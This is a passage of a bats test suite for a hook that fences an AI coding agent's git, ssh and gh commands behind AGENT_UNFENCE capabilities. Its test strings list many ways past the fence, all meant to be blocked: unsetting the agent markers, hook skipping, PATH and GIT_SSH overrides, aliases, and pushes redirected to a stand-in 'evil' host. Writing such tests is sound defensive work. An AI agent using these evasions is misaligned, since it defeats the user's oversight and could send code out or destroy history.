        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- the history capability -----------------------------------------------
# AGENT_UNFENCE=history lifts rebase / reset --soft / the cherry-pick forms
# that are not open by default, and nothing else.
# reset --hard, bare reset, and everything else stay blocked regardless.

@test "history allows rebase, cherry-pick and reset --soft, bare or with a ref" {
    for cmd in "git rebase main" "git cherry-pick abc1234" "git reset --soft HEAD~1" "git reset --soft"; do
        AGENT_UNFENCE=history run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "history does not lift reset --hard, --mixed, bare reset, push --force or branch moves" {
    for cmd in "git reset --hard HEAD" "git reset --mixed HEAD~1" "git reset" "git push --force" "git switch main"; do
        AGENT_UNFENCE=history run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "an unrelated capability does not lift the history fence" {
    AGENT_UNFENCE=branch run fire "git rebase main"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the history fence" {
    AGENT_UNFENCE= run fire "git rebase main"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the history fence" {
    AGENT_UNFENCE=historyish run fire "git rebase main"
    [ "$status" -eq 2 ]
}

@test "the history capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=history git rebase main"
    [ "$status" -eq 2 ]
}

@test "history lifts reset --soft only when nothing else on that reset says otherwise" {
    for cmd in "git reset --soft HEAD~1 --hard" "git reset --hard --soft HEAD~1" "git reset --soft --mixed" \
        "git reset --soft --merge x" "git reset --keep --soft x" "git reset --soft HEAD~1 && git reset --hard"; do
        AGENT_UNFENCE=history run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    AGENT_UNFENCE=history run fire "git reset --soft HEAD~2 && git status"
    [ "$status" -eq 0 ]
}

# -- the remote capability ------------------------------------------------
# AGENT_UNFENCE=remote lifts the remote-env category as a whole: ssh, scp,
# autossh, kubectl exec, gcloud compute ssh. git push is its own category
# and stays blocked regardless.

@test "remote allows the ssh family and kubectl exec" {
    for cmd in "ssh host whoami" "ssh lczyk@cantril.local uptime" "scp file host:/tmp/" \
        "autossh -M 0 host" "kubectl exec pod -- ls" "gcloud compute ssh my-vm"; do
        AGENT_UNFENCE=remote run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "remote does not lift push, branch, history or installs" {
    for cmd in "git push origin main" "git switch main" "git rebase main" "brew install jq"; do
        AGENT_UNFENCE=remote run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "remote does not lift a chained push after an ssh" {
    AGENT_UNFENCE=remote run fire "ssh host uptime && git push origin main"
    [ "$status" -eq 2 ]
}

@test "remote composes with other capabilities" {
    AGENT_UNFENCE=branch,remote run fire "ssh host whoami"
    [ "$status" -eq 0 ]
}

@test "an unrelated capability does not lift the remote fence" {
    AGENT_UNFENCE=branch run fire "ssh host whoami"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the remote fence" {
    AGENT_UNFENCE= run fire "ssh host whoami"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the remote fence" {
    AGENT_UNFENCE=remotely run fire "ssh host whoami"
    [ "$status" -eq 2 ]
}

@test "the remote capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=remote ssh host whoami"
    [ "$status" -eq 2 ]
}

# -- the push capability --------------------------------------------------
# AGENT_UNFENCE=push lifts a fast-forward `git push` to a configured remote by
# name. the forms that rewrite or delete remote refs, skip pre-push, push in
# bulk, or name a url or path stay blocked under every capability.

@test "push allows the plain, refspec, flag and wrapped forms of a fast-forward push" {
    for cmd in "git push" "git push origin feature/x" "git push -u origin feature/x" \
        "git push --set-upstream origin feature/x" "git push origin HEAD:refs/heads/feature/x" \
        "git push origin feature/x:feature/x" "git push -q -v --dry-run origin feature/x" \
        "git push -n origin feature/x" "git push --no-follow-tags origin feature/x" \
        "git push -o ci.skip origin feature/x" "git commit -m 'feat: x' && git push" \
        "git -C /tmp/ai/repo push origin feature/x" "git -c user.name=U push origin feature/x" \
        "git  push origin feature/x"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "push allows a line-continued git push" {
    AGENT_UNFENCE=push run fire "git push \\
origin feature/x"
    [ "$status" -eq 0 ]
}

# force -- every spelling

@test "push does not lift any spelling of force" {
    for cmd in "git push --force origin feature/x" "git push origin feature/x --force" \
        "git push -f origin feature/x" "git push -fu origin feature/x" "git push -uf origin feature/x" \
        "git push --force-with-lease origin feature/x" "git push --force-with-lease=feature/x:abc123 origin feature/x" \
        "git push --force-with-lease --force-if-includes origin feature/x" \
        "git push origin +feature/x" "git push origin +HEAD:main"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "push does not lift a line-continued --force" {
    AGENT_UNFENCE=push run fire "git push origin feature/x \\
--force"
    [ "$status" -eq 2 ]
}

# delete

@test "push does not lift any spelling of delete" {
    for cmd in "git push --delete origin feature/x" "git push -d origin feature/x" \
        "git push origin :feature/x" "git push origin :"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "push does not lift an scp-style or bare-path remote" {
    for cmd in "git push example.com:foo main" "git push host.com:path/repo.git" "git push vendor/thing main" \
        "git push user@host.com:repo.git main"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "push still allows a configured remote name with any refspec" {
    for cmd in "git push origin main:main" "git push origin HEAD:refs/heads/x" "git push -o ci.skip origin main"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "push allows refspecs with @{u} or a .git suffix" {
    for cmd in "git push origin HEAD@{u}:refs/heads/x" "git push origin HEAD:refs/heads/x.git" \
        "git push origin 'main@{upstream}:main'"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "push catches a url hidden behind a -o cluster or a bare . remote" {
    for cmd in "git push -uo x example.com:repo main" "git push -uo ci.skip /tmp/x main" \
        "git push . main" "git push .. main"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# bulk

@test "push does not lift bulk forms" {
    for cmd in "git push --mirror origin" "git push --prune origin" "git push --all origin" \
        "git push --branches origin" "git push --tags origin"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# git accepts any unambiguous prefix of a long option

@test "push does not lift abbreviated long options" {
    local abbrev
    for abbrev in --force-w --force-with --force-i --for --forc --de --del --dele --m --mi --mirr --pru --prun --al --b --br --branch --ta --tag --no-veri --no-verif --rece --receive --e --ex --exe --rep; do
        AGENT_UNFENCE=push run fire "git push $abbrev origin feature/x"
        [ "$status" -eq 2 ] || { echo "not blocked: $abbrev"; return 1; }
    done
}

@test "push keeps the harmless long options that share a prefix" {
    local flag
    for flag in --follow-tags --no-follow-tags --dry-run --porcelain --progress --atomic --thin --no-thin --set-upstream --push-option=x --signed --recurse-submodules=check --verbose --quiet --ipv4 --no-verbose --no-force-with-lease; do
        AGENT_UNFENCE=push run fire "git push $flag origin feature/x"
        [ "$status" -eq 0 ] || { echo "wrongly blocked: $flag"; return 1; }
    done
}

# redirects are files, not remotes

@test "push allows output redirected to a log file" {
    AGENT_UNFENCE=push run fire "git push origin feature/x > /tmp/ai/log/push.log 2>&1"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=push run fire "git push origin feature/x >/tmp/ai/log/push.log 2>/dev/null"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=push run fire "git push origin feature/x 2>&1 | tee /tmp/ai/log/push.log"
    [ "$status" -eq 0 ]
}

@test "push does not lift a substituted target or refspec" {
    AGENT_UNFENCE=push run fire "git push origin \$(cat /tmp/ai/target)"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push \$REMOTE feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push \${REMOTE} feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push origin \`cat /tmp/ai/target\`"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push origin \$'feature/x'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push -u origin \"\$(git branch --show-current)\""
    [ "$status" -eq 2 ]
}

@test "push allows HEAD in place of a substituted branch name" {
    AGENT_UNFENCE=push run fire "git push -u origin HEAD"
    [ "$status" -eq 0 ]
}

@test "push still blocks a url target next to a redirect" {
    AGENT_UNFENCE=push run fire "git push /tmp/ai/bare.git feature/x > /tmp/ai/log/push.log"
    [ "$status" -eq 2 ]
}

# plumbing that skips pre-push

@test "push does not lift send-pack, http-push or the remote transport helpers" {
    for cmd in "git send-pack origin feature/x" "git http-push https://host/o/r.git feature/x" \
        "git remote-https origin" "git-remote-https origin https://host/o/r.git" "git remote-ssh origin"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    run fire "git send-pack --force origin feature/x"
    [ "$status" -eq 2 ]
}

@test "git remote reads are not mistaken for a transport helper" {
    run fire "git remote -v"
    [ "$status" -eq 0 ]
    run fire "git remote show origin"
    [ "$status" -eq 0 ]
}

# the hooks read the agent markers from the environment

@test "push does not lift a push with the agent markers unset" {
    AGENT_UNFENCE=push run fire "env -u CLAUDECODE git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "env --unset=AGENT_SESSION -u OPENCODE_PID git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "unset CLAUDECODE AGENT_SESSION; git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "push does not lift a push with the agent markers rewritten" {
    AGENT_UNFENCE=push run fire "CLAUDECODE=0 git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "env AGENT_SESSION= git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "export CLAUDECODE=; git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "push does not lift a push under an emptied environment" {
    AGENT_UNFENCE=push run fire "env -i PATH=/usr/bin git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "env --ignore-environment git push origin feature/x"
    [ "$status" -eq 2 ]
}

# one-shot aliases and the environment reach the same layers

@test "a -c alias one-shot is blocked, capability or not" {
    run fire "git -c alias.p=push p origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git -c alias.p=push p origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git -c alias.pf='push --force' pf origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=history run fire "git -c alias.x='reset --hard' x"
    [ "$status" -eq 2 ]
    run fire "git --config-env=alias.p=P p"
    [ "$status" -eq 2 ]
}

@test "push does not lift --exec-path=<dir>" {
    AGENT_UNFENCE=push run fire "git --exec-path=/tmp/ai/evil push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "git --exec-path as a read stays allowed" {
    run fire "git --exec-path"
    [ "$status" -eq 0 ]
}

@test "push does not lift git config env overrides" {
    local v
    for v in GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null GIT_CONFIG_NOSYSTEM=1 "GIT_CONFIG_PARAMETERS='alias.p=push'" GIT_CONFIG_COUNT=1 GIT_DIR=/tmp/ai/x/.git GIT_WORK_TREE=/tmp/ai/x GIT_EXEC_PATH=/tmp/ai/evil "GIT_SSH_COMMAND='ssh -i /tmp/ai/k'" GIT_SSH=/tmp/ai/evil GIT_PROXY_COMMAND=/tmp/ai/evil GIT_NAMESPACE=x HOME=/tmp/ai/home XDG_CONFIG_HOME=/tmp/ai/cfg; do
        AGENT_UNFENCE=push run fire "$v git push origin feature/x"
        [ "$status" -eq 2 ] || { echo "not blocked: $v"; return 1; }
        AGENT_UNFENCE=push run fire "env $v git push origin feature/x"
        [ "$status" -eq 2 ] || { echo "not blocked: env $v"; return 1; }
        AGENT_UNFENCE=push run fire "export $v; git push origin feature/x"
        [ "$status" -eq 2 ] || { echo "not blocked: export $v"; return 1; }
    done
}

@test "git env overrides are blocked without any push too" {
    run fire "GIT_CONFIG_GLOBAL=/dev/null git commit -m 'feat: x'"
    [ "$status" -eq 2 ]
    run fire "HOME=/tmp/ai/home git status"
    [ "$status" -eq 2 ]
}

@test "harmless git env stays allowed" {
    AGENT_UNFENCE=push run fire "GIT_TRACE=1 GIT_CURL_VERBOSE=1 git push origin feature/x"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=push run fire "env GIT_TRACE=1 git push origin feature/x"
    [ "$status" -eq 0 ]
    run fire "GIT_AUTHOR_NAME=t GIT_PAGER=cat git log -1"
    [ "$status" -eq 0 ]
    run fire "GIT_EDITOR=true git commit -m 'feat: x'"
    [ "$status" -eq 0 ]
}

@test "HOME and PATH overrides are fenced, longer names ending in them are not" {
    run fire "env XDG_CACHE_HOME=/tmp/ai/cache go test ./..."
    [ "$status" -eq 0 ]
    run fire "export CARGO_HOME=/tmp/ai/cargo; git status"
    [ "$status" -eq 0 ]
    run fire "env PYTHONPATH=/tmp/ai/lib git log -1"
    [ "$status" -eq 0 ]
    run fire "env A=1 HOME=/tmp/ai/home git status"
    [ "$status" -eq 2 ]
    run fire "env A=1 PATH=/tmp/ai/evil git status"
    [ "$status" -eq 2 ]
}

@test "the env override block names the var it matched" {
    run fire "XDG_CONFIG_HOME=/tmp/ai/cfg git status"
    [ "$status" -eq 2 ]
    [[ "$output" == *"XDG_CONFIG_HOME="* ]] || { echo "unnamed: $output"; false; }
    run fire "env A=1 HOME=/tmp/ai/home git status"
    [[ "$output" == *"HOME="* && "$output" != *"XDG_CONFIG_HOME"* ]] || { echo "unnamed: $output"; false; }
}

# REGRESSION: container exec env flags were fenced as the local git env
@test "a container exec's payload and env flags don't reach the git env fence" {
    local cmd
    for cmd in \
        "lxc exec c --project p -- sh -c 'cd /w; setpriv --reuid 1001 env HOME=/home/u sh -c \"id\"'" \
        "lxc exec c --env HOME=/root -- id" \
        "incus exec c --env=XDG_CONFIG_HOME=/x -- id" \
        "docker run --rm -e HOME=/tmp img git status" \
        "podman exec -e GIT_DIR=/r/.git c git log -1" \
        "incus exec c -- sh -c 'env -u HOME true; PATH=/x git status'" \
        "true; lxc exec c -- sh -c 'HOME=/root id' < /dev/null 2>&1 | tail -1"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd: $output"; return 1; }
    done
}

@test "a container exec doesn't excuse a local env override beside it" {
    local cmd
    for cmd in \
        "lxc exec c -- true; HOME=/tmp/ai/h git status" \
        "lxc exec c -- echo \"it's\"; HOME=/tmp/ai/h git status; echo 'x'" \
        "lxc exec c -- echo it\\'s; HOME=/tmp/ai/h git status; echo \\'" \
        "lxc exec c -- sh -c \"\$(HOME=/tmp/ai/h git status)\"" \
        "lxc exec c -- id && env HOME=/tmp/ai/h git status" \
        "docker run img id | XDG_CONFIG_HOME=/tmp/ai/c git status" \
        "make -e HOME=/tmp/ai/h" \
        "lxc exec c -- id; PATH=/tmp/ai/evil git status" \
        "lxc exec c -- id; unset HOME; git status"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; return 1; }
    done
}

@test "a command inside a substitution or subshell is fenced like a bare one" {
    local cmd
    for cmd in "echo \$(git reset --hard)" "(git reset --hard)" "x=\`git reset --hard\`" \
        "echo \$(git push origin main)" "echo \`git push origin main\`" "(git -C /tmp/ai/x push origin main)" \
        "x=\$(git tag v1)" "git tag \`echo v1\`" "git config \$(echo user.name x)" \
        "echo \$(gh pr comment 1 -b x)" "\$(HOME=/tmp/ai/h git status)" \
        "\$(git -c core.hooksPath=/dev/null commit -m x)" "true; (git reset --hard)" \
        "cat <(git push origin main)" "true &&(git reset --hard)"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; return 1; }
    done
}

@test "a regex group in a quoted pattern is not a subshell" {
    local cmd
    for cmd in "grep -nE '(git rm|rm)' f" "grep -E '(git push|x)' f" "rg '(git reset --hard)' f"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; return 1; }
    done
}

@test "read forms stay readable behind a redirect or a substitution" {
    local cmd
    for cmd in "git branch --show-current 2>/dev/null" "git branch --show-current 2>&1" \
        "git branch --show-current > /tmp/ai/b" "x=\$(git branch --show-current)" \
        "x=\`git branch --show-current\`" "echo \"\$(git branch --show-current)\"" \
        "git branch --format='%(refname:short)'" "git config user.name 2>/dev/null" \
        "git tag -l 'v*' 2>/dev/null"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; return 1; }
    done
}

@test "gh env override names are matched whole" {
    AGENT_UNFENCE=pr run fire "env MY_GH_TOKEN=x gh pr create -t 'feat: x' -b y"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "env GH_TOKEN=x gh pr create -t 'feat: x' -b y"
    [ "$status" -eq 2 ]
}

@test "PATH is not rewritten around git or gh" {
    AGENT_UNFENCE=push run fire "PATH=/tmp/ai/evil:\$PATH git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "env PATH=/tmp/ai/evil gh pr create --fill"
    [ "$status" -eq 2 ]
    run fire "export PATH=/tmp/ai/evil:\$PATH; git status"
    [ "$status" -eq 2 ]
    run fire "PATH=/tmp/ai/evil:\$PATH /usr/bin/git status"
    [ "$status" -eq 2 ]
}

@test "PATH may be rewritten around anything else" {
    run fire "PATH=/opt/homebrew/bin:\$PATH make test"
    [ "$status" -eq 0 ]
    run fire "env PATH=/tmp/ai/bin:\$PATH cargo build"
    [ "$status" -eq 0 ]
}

@test "marker tampering is blocked without any push in the command" {
    run fire "unset CLAUDECODE"
    [ "$status" -eq 2 ]
    run fire "env -u AGENT_SESSION make release"
    [ "$status" -eq 2 ]
}

# hook and remote-side bypasses

@test "push does not lift hook bypasses, --repo or --exec and --receive-pack" {
    for cmd in "git push --no-verify origin feature/x" "git -c core.hooksPath=/dev/null push origin feature/x" \
        "git push --receive-pack=/tmp/ai/evil origin feature/x" "git push --exec=/tmp/ai/evil origin feature/x" \
        "git push --repo=https://github.com/o/r.git feature/x" "git push --repo origin feature/x"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# targets that are not a configured remote name

@test "push does not lift a url, scp-style, path or .git target" {
    for cmd in "git push https://github.com/o/r.git feature/x" "git push git@github.com:o/r.git feature/x" \
        "git push ssh://git@host/o/r feature/x" "git push file:///tmp/ai/bare.git feature/x" \
        "git push /tmp/ai/bare.git feature/x" "git push ./bare feature/x" "git push ../bare feature/x" \
        "git push ~/bare feature/x" "git push evil.git feature/x"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# one-shot config that redirects or widens the push

@test "push does not lift one-shot config that redirects or widens the push" {
    for cmd in "git -c remote.origin.pushurl=git@evil:o/r.git push origin feature/x" \
        "git -cremote.origin.url=git@evil:o/r.git push origin feature/x" \
        "git -c url.git@evil:.pushInsteadOf=git@github.com: push origin feature/x" \
        "git -c push.default=matching push" "git -c branch.main.pushRemote=evil push" \
        "git -c remote.pushDefault=evil push" "git --config-env=remote.origin.pushurl=EVIL push origin feature/x"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "a -c push.* one-shot on a non-push subcommand stays allowed" {
    run fire "git -c push.default=simple status"
    [ "$status" -eq 0 ]
}

# chains

@test "push does not lift a force push chained after a clean one" {
    AGENT_UNFENCE=push run fire "git push origin feature/x && git push --force origin feature/x"
    [ "$status" -eq 2 ]
}

@test "push does not lift a delete chained after a clean push" {
    AGENT_UNFENCE=push run fire "git push origin feature/x; git push origin :feature/x"
    [ "$status" -eq 2 ]
}

@test "push does not lift a url push on the second line of a script" {
    AGENT_UNFENCE=push run fire "git push origin feature/x
git push git@evil:o/r.git feature/x"
    [ "$status" -eq 2 ]
}

# push lifts push only

@test "push does not lift other categories" {
    for cmd in "git tag v1.0" "git switch main" "git rebase main" "git remote add evil git@evil:o/r.git" \
        "git config push.default matching" "gh pr create --fill"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "push composes with other capabilities" {
    AGENT_UNFENCE=branch,push run fire "git push -u origin feature/x"
    [ "$status" -eq 0 ]
}

@test "an unrelated capability does not lift the push fence" {
    AGENT_UNFENCE=pr run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=meta run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the push fence" {
    AGENT_UNFENCE= run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the push fence" {
    AGENT_UNFENCE=pushy run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=nopush run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "the push capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=push git push origin feature/x"
    [ "$status" -eq 2 ]
    run fire "AGENT_UNFENCE=push git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "the push fence names the capability in its reason" {
    run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=push"* ]]
}

@test "the hard push fence does not name a capability" {
    AGENT_UNFENCE=push run fire "git push --force origin feature/x"
    [ "$status" -eq 2 ]
    [[ "$output" != *"AGENT_UNFENCE=push"* ]] || false
    [[ "$output" == *"every capability"* ]]
}

@test "push does not lift a quoted force, delete or +refspec" {
    for cmd in "git push origin \"+main\"" "git push origin ':main'" "git push origin \"--force\"" \
        "git push \"--force\" origin main" "git push origin '+HEAD:main'" "git push \"-f\" origin" \
        "git push origin \"--delete\" x"; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git push origin \"main\"" "git push 'origin' HEAD" "git push -u \"origin\" \"feature/x\""; do
        AGENT_UNFENCE=push run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- the pr capability ----------------------------------------------------
# AGENT_UNFENCE=pr lifts `gh pr create` against the current repo. the title,
# when given inline, carries a conventional commits prefix; the body -- inline
# or a file -- is ascii with no agent attribution. every other gh write, and
# git push, stay where they were.

@test "pr allows gh pr create with a conventional title, in any quoting" {
    for cmd in "gh pr create --title 'feat: thing' --body 'does x'" "gh pr create -t 'fix(hooks): thing' -b 'body'" \
        "gh pr create --title='docs: thing' --body='b'" "gh pr create -t \"chore: thing\" -b b" \
        "gh pr create -t refactor: -b b" "gh pr create -t 'feat!: break' -b b" \
        "gh pr create -t 'fix?: unverified' -b b"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "pr allows --fill, --web and reviewer / label / base flags" {
    for cmd in "gh pr create --fill" "gh pr create -f" "gh pr create --fill-first --draft" \
        "gh pr create --web" "gh pr create --fill --base main --head feature/x -r someone -l bug -a @me" \
        "gh  pr  create --fill"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "pr allows a heredoc body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body \"\$(cat <<'EOF'
this PR adds x.

- one
- two
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "pr allows a readable absolute body file" {
    printf 'this PR adds x.\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -F $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file=$BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
}

@test "pr allows a quoted absolute body file" {
    printf 'this PR adds x.\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file \"$BATS_TEST_TMPDIR/body.md\""
    [ "$status" -eq 0 ]
}

@test "pr allows gh pr create after a read on the same line" {
    AGENT_UNFENCE=pr run fire "gh pr view 1 || gh pr create --fill"
    [ "$status" -eq 0 ]
}

# not without the capability

@test "gh pr create stays blocked without the capability" {
    run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=pr"* ]]
}

# current repo only

@test "pr does not lift -R or --repo" {
    for cmd in "gh pr create --fill -R o/r" "gh pr create --fill --repo o/r" "gh pr create --fill --repo=o/r"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# title

@test "pr blocks a title without a conventional prefix" {
    for cmd in "gh pr create -t 'Add thing' -b b" "gh pr create -t 'Feat: thing' -b b" \
        "gh pr create -t 'feat:thing' -b b" "gh pr create -t 'feature: thing' -b b"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "pr blocks a title built by command substitution" {
    AGENT_UNFENCE=pr run fire "gh pr create -t \"\$(head -1 /tmp/ai/msg)\" -b b"
    [ "$status" -eq 2 ]
}

@test "pr blocks a title on a second gh pr create in the chain" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: ok' -b b && gh pr create -t 'Bad' -b b"
    [ "$status" -eq 2 ]
}

# gh short flags glue their value and stack behind the booleans

@test "pr checks a glued -t value" {
    AGENT_UNFENCE=pr run fire "gh pr create -t'Add thing' -b b"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -tAdd -b b"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t'feat: thing' -b b"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t=feat: -b b"
    [ "$status" -eq 0 ]
}

@test "pr checks -t stacked behind boolean short flags" {
    AGENT_UNFENCE=pr run fire "gh pr create -dt 'Add thing' -b b"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -dwt'Add thing' -b b"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -dt 'feat: thing' -b b"
    [ "$status" -eq 0 ]
}

@test "pr blocks -R glued or stacked" {
    AGENT_UNFENCE=pr run fire "gh pr create --fill -Ro/r"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -fR o/r"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -dfR o/r"
    [ "$status" -eq 2 ]
}

@test "pr checks a glued or stacked -F body file" {
    printf 'does x\n\nCo-Authored-By: Claude <noreply@anthropic.com>\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -F$BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -dF $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 2 ]
    printf 'does x\n' > "$BATS_TEST_TMPDIR/clean.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -F$BATS_TEST_TMPDIR/clean.md"
    [ "$status" -eq 0 ]
}

@test "pr does not mistake -r / -l / -T for -R / -t / -F" {
    AGENT_UNFENCE=pr run fire "gh pr create --fill -r someone -l wontfix -T pull_request_template.md"
    [ "$status" -eq 0 ]
}

# text must be literal

@test "pr blocks a body read from a file by substitution" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat /tmp/ai/body.md)\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\`cat /tmp/ai/body.md\`\""
    [ "$status" -eq 2 ]
}

@test "pr blocks a body from a variable" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$BODY\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\${BODY}\""
    [ "$status" -eq 2 ]
}

@test "pr blocks ansi-c quoting, which rebuilds banned text from escapes" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \$'Co-Auth\\x6fred-By: x'"
    [ "$status" -eq 2 ]
}

@test "pr blocks a substitution hidden behind a pipe in the body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b 'a | \$(cat /tmp/ai/body.md)'"
    [ "$status" -eq 2 ]
}

@test "pr blocks a substitution elsewhere on the line" {
